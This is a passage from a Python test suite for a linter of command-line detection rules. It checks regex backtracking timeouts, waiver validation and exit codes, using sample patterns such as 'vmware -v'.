        rc.CLOCK.stop()
        self.addCleanup(rc.CLOCK.stop)
        with mock.patch.object(rc, "SECONDS", 1), mock.patch.object(rc, "RUN", "import time; time.sleep(1.5)\n" + rc.RUN):
            self.assertEqual(self.said("regex-backtracking", {"selection": {"CommandLine|re": r"\s/tmp/\S+$"}}), [])

    def test_a_clock_that_breaks_is_not_a_crash(self):
        rc.CLOCK.stop()
        self.addCleanup(rc.CLOCK.stop)
        with mock.patch.object(rc, "RUN", "raise SystemExit('no memory')"):
            self.one("error", "could not be timed: Python did not start: no memory", self.said("regex-backtracking", {"selection": {"CommandLine|re": "x"}}))

    def test_one_long_line(self):
        slow = r"(^|[;&|(){}\x60]|[^\S ])[\s\x22\x27]*(\S*/)?vmware\s+-v"  # like our ESXi rule before its review
        with mock.patch.object(rc, "SLOW", 1e-6):  # a fast computer must not take these for sound ones
            for regex in (slow, r"[;&]\s*\x22?\s*kill\s", r"\s+-v"):
                self.one("note", "seconds on a line of", self.said("regex-backtracking", {"selection": {"CommandLine|re": regex}}))
            self.one("note", "seconds on a line of", self.said("regex-backtracking", {"selection": {"CommandLine|re": r"\srun\s+\s*-v"}}, match=[("/usr/bin/sh", "sh -c run -v")]))
        endless = r"\s*\s*\s*vmware"  # quick on 40 spaces, hours on 5000: no computer finishes it in time
        with mock.patch.object(rc, "SECONDS", 1):
            self.one("note", "more than 1 seconds on a line of 5000 characters that repeats '\\n'", self.said("regex-backtracking", {"selection": {"CommandLine|re": endless}}))
        self.assertEqual(self.said("regex-backtracking", {"selection": {"CommandLine|re": r"(^|[\s/;&|(])vmware\s+-v"}}, match=[("/usr/bin/sh", "sh -c vmware -v")]), [])


class Waivers(Case):
    D = {"selection": {"CommandLine|re": r"vmware -v"}}

    def test_a_waiver_needs_a_reason_and_a_known_check(self):
        found = self.found(self.D, dataset={"check_waivers": {"single-space": "the tool prints this line itself"}})
        self.assertEqual([x["waived"] for x in found if x["check"] == "single-space"], ["the tool prints this line itself"])
        self.assertIn(("error", "dataset.yml waives single-space without a reason"), self.said("check-waivers", self.D, dataset={"check_waivers": {"single-space": "no"}}))
        self.one("error", "which is not a check", self.said("check-waivers", self.D, dataset={"check_waivers": {"spaces": "a reason that is long"}}))
        self.one("note", "drop the waiver", self.said("check-waivers", self.D, dataset={"check_waivers": {"shell-builtin": "a reason that is long"}}))
        self.one("error", "must be {check: reason}", self.said("check-waivers", self.D, dataset={"check_waivers": ["single-space"]}))

    def run_it(self, *args):
        out = io.StringIO()
        with mock.patch.object(sys, "argv", ["rule_check.py", "--root", str(self.root), *args]), contextlib.redirect_stdout(out):
            return rc.main(), out.getvalue()

    def test_the_exit_code(self):
        self.found(self.D)
        self.assertEqual(self.run_it("--all")[0], 1)
        lines = {"match": [("/usr/bin/vmware", "vmware -v")], "no_match": [("/usr/bin/vmware", "vmware x")]}
        self.found(self.D, dataset={"check_waivers": {"single-space": "the tool prints this line itself"}}, **lines)
        code, said = self.run_it("linux_a_test")
        self.assertEqual(code, 0, said)
        self.assertIn("1 waived", said)

    def test_a_rule_that_cannot_be_read(self):
        self.found(self.D, condition="nothing and here")
        code, said = self.run_it("--all")
        self.assertEqual(code, 1)
        self.assertIn("readable", said)


if __name__ == "__main__":
    unittest.main()
